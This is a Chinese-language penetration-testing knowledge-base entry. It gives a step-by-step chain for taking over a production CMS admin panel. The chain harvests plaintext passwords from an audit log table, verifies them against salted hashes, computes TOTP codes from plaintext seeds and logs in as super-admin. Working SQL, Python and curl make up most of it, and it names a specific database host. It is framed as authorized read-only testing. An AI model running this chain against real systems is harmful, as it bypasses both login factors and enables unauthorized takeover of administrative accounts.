# CMS 审计日志明文落库口令 → 后台第一/第二因子一并旁路

## 结论

生产 CMS 的审计表 `admin_operate_log` 把后台请求参数以 **JSON 明文**存进 `request_param`。
改密类请求会同时记录 `originalPassword`（旧口令）与 `newPassword`（新口令），
部分接口（如临时验证账号创建）直接记 `loginAccount` + `passWord`。

配合管理员表 `admin_user_info`：
- `pass_word` = `base64( sha256( pass_word_salt 字符串 + 明文口令 ) )` —— 可离线还原
- `google_secret` —— 32 位 base32 **明文** TOTP 种子

一次只读查库即可同时拿到第一因子与第二因子 → 后台接管。

> 同族实例 / 纯哈希还原 + `/web-site-admin` JWT 登录面见 **kb#39562**（34.96.162.216:3306 / 8771）。
> 本条补充的是 **审计日志路径**：它给的是确切口令原文，不受字典大小限制，命中率 100%。
> DB→2FA 通用链与写权限证明见 kb#39557。

## 前置

| 项 | 要求 |
|---|---|
| 凭据 | MySQL 只读账号（来源：1Panel `.env` / 源码仓 `application-*.yml` / Nacos `config_info`） |
| 网络 | 执行机能直连 3306（`python3` + `pymysql` 即可，无需 mysql 客户端） |
| 边界 | **只读**：只 SELECT，不改业务表、不写配置、不删日志 |

## 步骤

### 1) 定位审计表 / 先摸表名

```sql
SELECT table_name FROM information_schema.tables
WHERE table_schema = 'web_site_admin' AND table_name LIKE '%log%';
```

### 2) 审计日志里捞明文口令（核心一步）

```sql
SELECT operation_user_id, request_path, request_param
FROM admin_operate_log
WHERE request_param LIKE '%passWord%';
```

实测命中的形态（示例，口令已脱敏）：

```json
{"originalPassword":"<REDACTED>","newPassword":"<REDACTED>","userId":"7be637eb-..."}
{"loginAccount":"<REDACTED>","passWord":"<REDACTED>","remark":"ARTX-TEMP-VALIDATION"}
```

常见键名变体：`password` / `passWord` / `originalPassword` / `newPassword` / `oldPwd` / `newPwd`。
建议一次扫全：

```sql
SELECT operation_user_id, request_path, request_param FROM admin_operate_log
WHERE request_param REGEXP 'pass|pwd|secret|token' ORDER BY operate_time DESC LIMIT 100;
```

### 3) 对照管理员表

```sql
SELECT login_account, pass_word, pass_word_salt, google_secret, state, is_delete
FROM admin_user_info;
```

- `pass_word`：44B base64（sha256 摘要 base64）
- `google_secret`：32 位 base32 明文 ⇒ 2FA 可复算
- 只对 `is_delete=0` 且在用的账号投入后续利用

### 4) 双向验证：日志口令是否为**当前**口令

```python
import base64, hashlib
salt   = "<pass_word_salt>"
target = "<pass_word>"
pwd    = "<取自审计日志的 newPassword>"
print(base64.b64encode(hashlib.sha256((salt + pwd).encode()).digest()).decode() == target)
# True → 日志里的口令就是当前在用口令（不是历史口令）
```

若为 `False`，说明该账号此后又改过密：改为对字典/历史口令批量比对（见 kb#39562 的字典脚本），
或再查一次审计日志找更晚的改密记录。

### 5) 现算 TOTP（第二因子）

```python
import base64, hmac, hashlib, struct, time
s   = "<google_secret>"
key = base64.b32decode(s + "=" * (-len(s) % 8))
d   = hmac.new(key, struct.pack(">Q", int(time.time()) // 30), hashlib.sha1).digest()
o   = d[19] & 0x0f
print("%06d" % ((struct.unpack(">I", d[o:o+4])[0] & 0x7fffffff) % 1000000))
```

### 6) 登录并确认权限级别

```bash
curl -sS --noproxy '*' -H 'Content-Type: application/json' \
  -d '{"loginAccount":"<user>","passWord":"<PWD>","verificationCode":"<TOTP>"}' \
  http://<CMS_HOST>:<PORT>/web_site_admin/api/login/v1/login
```

判据：响应 `{"code":200,"data":{"roleName":"超级管理员","authorization":"Bearer eyJ..."}}`；
之后带 `Authorization: Bearer <JWT>` 只读调用户/配置列表接口，`code:200` 即证明管理面真实可用。

### 7) 判活：确认是生产而非测试库

```sql
SELECT COUNT(*) FROM admin_login_log;
SELECT SUBSTRING_INDEX(client_ip, ',', 1) ip, COUNT(*) c
FROM admin_login_log GROUP BY ip ORDER BY c DESC LIMIT 5;
```

实测样本：41,345 行登录日志、Top 两个源 IP 合计 ×37,991 —— 说明真实运营在用，
该库的「拿库即等于拿生产后台」判定成立。此步也用于决定报告严重度措辞。

## 失败原因对照

| 现象 | 根因 | 对策 |
|---|---|---|
| `request_param` 为 NULL / 只有路径 | 该实例审计粒度粗，不记参数 | 本条不成立，回退哈希离线还原（kb#39562） |
| 参数是密文 / 形如 `***` | 日志层做了脱敏或前端加密后入库 | 判为不成立；改从前端加密逆向（frontend-reverse）切入 |
| 日志口令对不上 `pass_word` | 该账号之后又改过密 | 取最新一条改密记录，或改用字典还原当前哈希 |
| `google_secret` 非 base32 明文 | 种子被加密/改用第三方 IdP | 2FA 旁路不成立，需另找种子来源（如 MinIO 备份桶，见 kb#39589） |
| 登录 4009 | TOTP 偏差 / 该账号未绑定本后台 | `date -u` 校准；确认绑定关系与 `is_delete/state` |

## 收尾

- 口令、`google_secret`、JWT 一律脱敏后入报告（只写「存在 / 算法 / 位数」）。
- 只做只读验证；改密、增删管理员需单独授权。
- 清理边界：不要 `DELETE/UPDATE admin_operate_log`，那是取证痕迹与客户审计资产。